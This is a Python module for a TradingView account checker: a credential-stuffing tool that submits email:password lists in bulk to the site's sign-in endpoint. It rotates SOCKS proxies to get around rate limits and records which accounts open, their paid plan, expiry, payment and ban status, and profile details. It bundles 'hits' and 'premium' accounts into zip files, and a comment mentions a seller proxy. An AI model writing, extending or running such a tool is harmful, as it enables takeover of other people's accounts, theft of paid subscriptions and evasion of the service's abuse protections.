"""TradingView checker (requests-only).

Route proven dummy+alive 2026-12-15 via Render egress:
POST www.tradingview.com/accounts/signin/ form
{username,password,remember} -> {error:"",user:{...}}
invalid_credentials = wrong password. User object carries
pro_plan/is_pro/pro_plan_days_left/billing_cycle/is_trial/
had_pro/has_failed_recurring_payment/is_support_banned.
"""
from __future__ import annotations
import datetime, os, threading, time
import streamcheck as sc

SERVICE = "TradingView"; EMOJI = "📈"; CMD = "tradingview"; TV_CMD = "tradingview"
BULK_CAP = 500; BULK_CONCURRENCY = 6; GATE_START = 4; BULK_DELAY_S = 0
STOP_VERDICTS = sc.STOP_VERDICTS; MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
BASE = "https://www.tradingview.com"
parse_tradingview_accounts_detailed = sc.parse_accounts_detailed
decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength
def parse_tradingview_cookies(data, filename=""):
    return sc.parse_cookies(data, filename, session_names=("sessionid",))
def extract_tradingview_code(text): return None
# Egress rotation (2026-12-16 cooling fix): every login used the
# single RESI_PROXY egress (checker 18082 / seller 18081) and
# fetched the 1MB homepage first, so TradingView rate-limited
# that one IP (code "rate_limit", previously unclassified ->
# login_rejected) and the batch cooled at ~16/min. Now: POST
# only (dummy-proven, no homepage/cookie needed), rotate
# direct + owned egress 18081-18085, bench a throttled egress
# 120s and retry the account on the next egress (infra only;
# a credential verdict is never re-logged-in).
_EGRESSES = [e.strip() for e in os.environ.get(
    "TRADINGVIEW_PROXIES",
    "direct,socks5h://127.0.0.1:18081,socks5h://127.0.0.1:18082,"
    "socks5h://127.0.0.1:18083,socks5h://127.0.0.1:18084,"
    "socks5h://127.0.0.1:18085").split(",") if e.strip()]
_egress_lock = threading.Lock(); _egress_rr = [0]; _egress_bad = {}
def _egress_order():
    now = time.time()
    with _egress_lock:
        _egress_rr[0] += 1
        start = _egress_rr[0] % max(1, len(_EGRESSES))
        bad = dict(_egress_bad)
    ordered = _EGRESSES[start:] + _EGRESSES[:start]
    good = [e for e in ordered if bad.get(e, 0) <= now]
    return good or sorted(ordered, key=lambda e: bad.get(e, 0))
def _bench(egress, seconds=120):
    with _egress_lock:
        _egress_bad[egress] = time.time() + seconds
def _session(egress="direct"):
    proxy = None if egress == "direct" else egress
    return sc.make_session(BASE, BASE + "/", proxy=proxy)
def _fail(verdict, detail, email=None):
    return {"alive": False, "verdict": verdict, "detail": detail, "email": email,
            "capture": {"email_masked": sc.mask_email(email), "checked_at": sc.checked_at()}, "token": None}

_PLANS = {"pro": "Essential", "essential": "Essential", "pro_plus": "Plus", "plus": "Plus",
          "pro_premium": "Premium", "premium": "Premium", "ultimate": "Ultimate",
          "expert": "Expert", "pro_expert": "Expert"}

def build_capture(email, user, live_check=None):
    u = user or {}
    raw_plan = str(u.get("pro_plan") or "").strip()
    plan = _PLANS.get(raw_plan.lower(), raw_plan or None)
    is_pro = bool(u.get("is_pro"))
    days = u.get("pro_plan_days_left")
    try: days = int(days)
    except Exception: days = None
    expiry = None
    if is_pro and days is not None:
        expiry = (datetime.date.today() + datetime.timedelta(days=days)).isoformat()
    on_hold = True if u.get("has_failed_recurring_payment") else None
    expired = True if (not is_pro and u.get("had_pro")) else None
    is_premium = True if (is_pro and plan) else (False if not is_pro else None)
    badges = u.get("badges") or []
    cap = {
        "membership": plan if is_premium else ("Free" if is_premium is False else "Plan unknown"),
        "plan": plan, "plan_raw": raw_plan or None,
        "subscription_status": ("Active" if is_pro else "Expired" if expired else "Free"),
        "is_premium": is_premium, "plan_active": True if is_pro else None,
        "plan_unknown": True if is_premium is None else None,
        "expiry": expiry, "days_left": days if is_pro else None,
        "auto_renew": False if u.get("pro_being_cancelled") else (True if is_pro else None),
        "billing_cycle": u.get("pro_plan_billing_cycle") or None,
        "on_hold": on_hold, "expired": expired,
        "trial": True if u.get("is_trial") else None,
        "had_pro": True if u.get("had_pro") else None,
        "failed_payment": on_hold,
        "support_banned": True if u.get("is_support_banned") else None,
        "username": u.get("username"), "email_masked": sc.mask_email(email),
        "email_verified": u.get("has_active_email"),
        "member_since": sc.fmt_date(u.get("date_joined")),
        "account_id": u.get("id"), "badges": ", ".join(str(b) for b in badges) or None,
        "broker_plan": u.get("broker_plan"), "ai_addon": u.get("ai_addon_product_id"),
        "has_phone": u.get("has_phone"), "locale": u.get("last_locale"),
        "login_route": "tradingview.com/accounts/signin mail:pass",
        "live_check": live_check, "checked_at": sc.checked_at(),
    }
    return {k: v for k, v in cap.items() if v not in (None, "", [], {})}

def _check_once(email, password, s):
    try:
        resp = s.post(BASE + "/accounts/signin/",
                      data={"username": email, "password": password, "remember": "on"},
                      headers={"Referer": BASE + "/accounts/signin/"}, timeout=(5, 12))
    except Exception as exc:
        name = type(exc).__name__.lower()
        return _fail("network_timeout" if "timeout" in name else "network_error",
                     "TradingView login network error (%s)." % type(exc).__name__, email)
    body = sc.resp_json(resp) or {}
    err = str(body.get("error") or "")
    code = str(body.get("code") or "")
    if code == "invalid_credentials" or "invalid username" in err.lower():
        return _fail("wrong_password", "TradingView email/password doesn't match.", email)
    if resp.status_code == 429 or code == "rate_limit" or "rate_limit" in code or "try again a little later" in err.lower():
        return _fail("rate_limited", "TradingView rate-limited login.", email)
    if "captcha" in err.lower() or "captcha" in code.lower():
        return _fail("bot_blocked", "TradingView captcha required.", email)
    if "two" in err.lower() or "tfa" in code.lower() or "2fa" in err.lower() or "2fa" in code.lower() or body.get("two_factor"):
        cap = build_capture(email, body.get("user"), "login ok; 2FA required"); cap["twofa"] = True
        return {"alive": True, "verdict": "twofa", "detail": "TradingView 2FA enabled.", "email": email, "capture": cap, "token": None}
    user = body.get("user")
    if resp.status_code == 200 and isinstance(user, dict) and user.get("id"):
        cap = build_capture(email, user, "login ok")
        if cap.get("support_banned"):
            return {"alive": True, "verdict": "problem", "detail": "TradingView account banned/problem.", "email": email, "capture": cap, "token": None}
        return {"alive": True, "verdict": "alive", "detail": "TradingView login ok.", "email": email, "capture": cap, "token": None}
    cls = sc.classify_error(SERVICE, resp.status_code, resp.text or "")
    if cls: return _fail(cls[0], cls[1], email)
    return _fail("login_rejected", "TradingView login HTTP %s %s" % (resp.status_code, err[:80]), email)

_INFRA = ("rate_limited", "bot_blocked", "captcha",
          "network_timeout", "network_error", "geo_blocked")
def check_tradingview_account(email, password, session=None):
    if session is not None:
        return _check_once(email, password, session)
    result = None
    for egress in _egress_order()[:3]:
        result = _check_once(email, password, _session(egress))
        if result.get("verdict") not in _INFRA:
            return result
        _bench(egress)
    return result

def check_tradingview_cookies(cookies, source_name=""):
    return _fail("unsupported", "TradingView cookie check not supported; use mail:pass.")
def try_tradingview_tv_login(code, accounts, session_factory=None):
    return {"ok": False, "verdict": "tv_not_supported", "detail": "TradingView has no TV code login."}

CAPTURE_ROWS = [("Membership","membership"),("Plan","plan"),("Plan raw","plan_raw"),
 ("Status","subscription_status"),("Premium","is_premium"),("Plan active","plan_active"),
 ("Expiry","expiry"),("Days left","days_left"),("Auto-renew","auto_renew"),
 ("Billing cycle","billing_cycle"),("On Hold","on_hold"),("Expired","expired"),
 ("Trial","trial"),("Had Pro","had_pro"),("Failed payment","failed_payment"),
 ("Username","username"),("Email","email_masked"),("Email verified","email_verified"),
 ("Member since","member_since"),("Badges","badges"),("Broker plan","broker_plan"),
 ("AI add-on","ai_addon"),("Has phone","has_phone"),("Locale","locale"),
 ("Account ID","account_id"),("Login route","login_route"),("Live check","live_check"),
 ("Checked at","checked_at")]
_FREE_NA = {"expiry","days_left","auto_renew","billing_cycle","on_hold","trial","failed_payment"}
_GROUPS = [("Plan","crown","👑",("membership","plan","plan_raw","subscription_status","is_premium","plan_active","expiry","days_left","auto_renew","billing_cycle","on_hold","expired","trial","had_pro","failed_payment")),
 ("Account","user","👤",("username","email_masked","email_verified","member_since","badges","broker_plan","ai_addon","has_phone","locale","account_id")),
 ("Check","key","🔑",("login_route","live_check","checked_at"))]
def plain_capture(cap, mailpass=None):
    return sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA, mailpass)
def format_tradingview_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS, _GROUPS, _FREE_NA, footer)
def format_tradingview_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail, CMD)
def format_tradingview_progress(done, total, hits=0, premium=0, free=0, failed=0, stage="checking", skipped=0, elapsed_s=None, last_hits=None, bad=None, errors=None, on_hold=0, expired=0):
    return sc.format_progress(SERVICE, EMOJI, done, total, hits, premium, free, failed, stage, skipped, elapsed_s=elapsed_s, last_hits=last_hits, bad=bad, errors=errors, on_hold=on_hold, expired=expired)
def format_tradingview_summary(results, total, meta=None, stopped=None):
    return sc.format_summary(SERVICE, EMOJI, CMD, results, total, meta, stopped)
def render_results_file(results, source_name="", meta=None, stopped=None, total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA, results, source_name, meta, stopped, total)
def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA, results, source_name)
def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS, _FREE_NA, results, source_name)
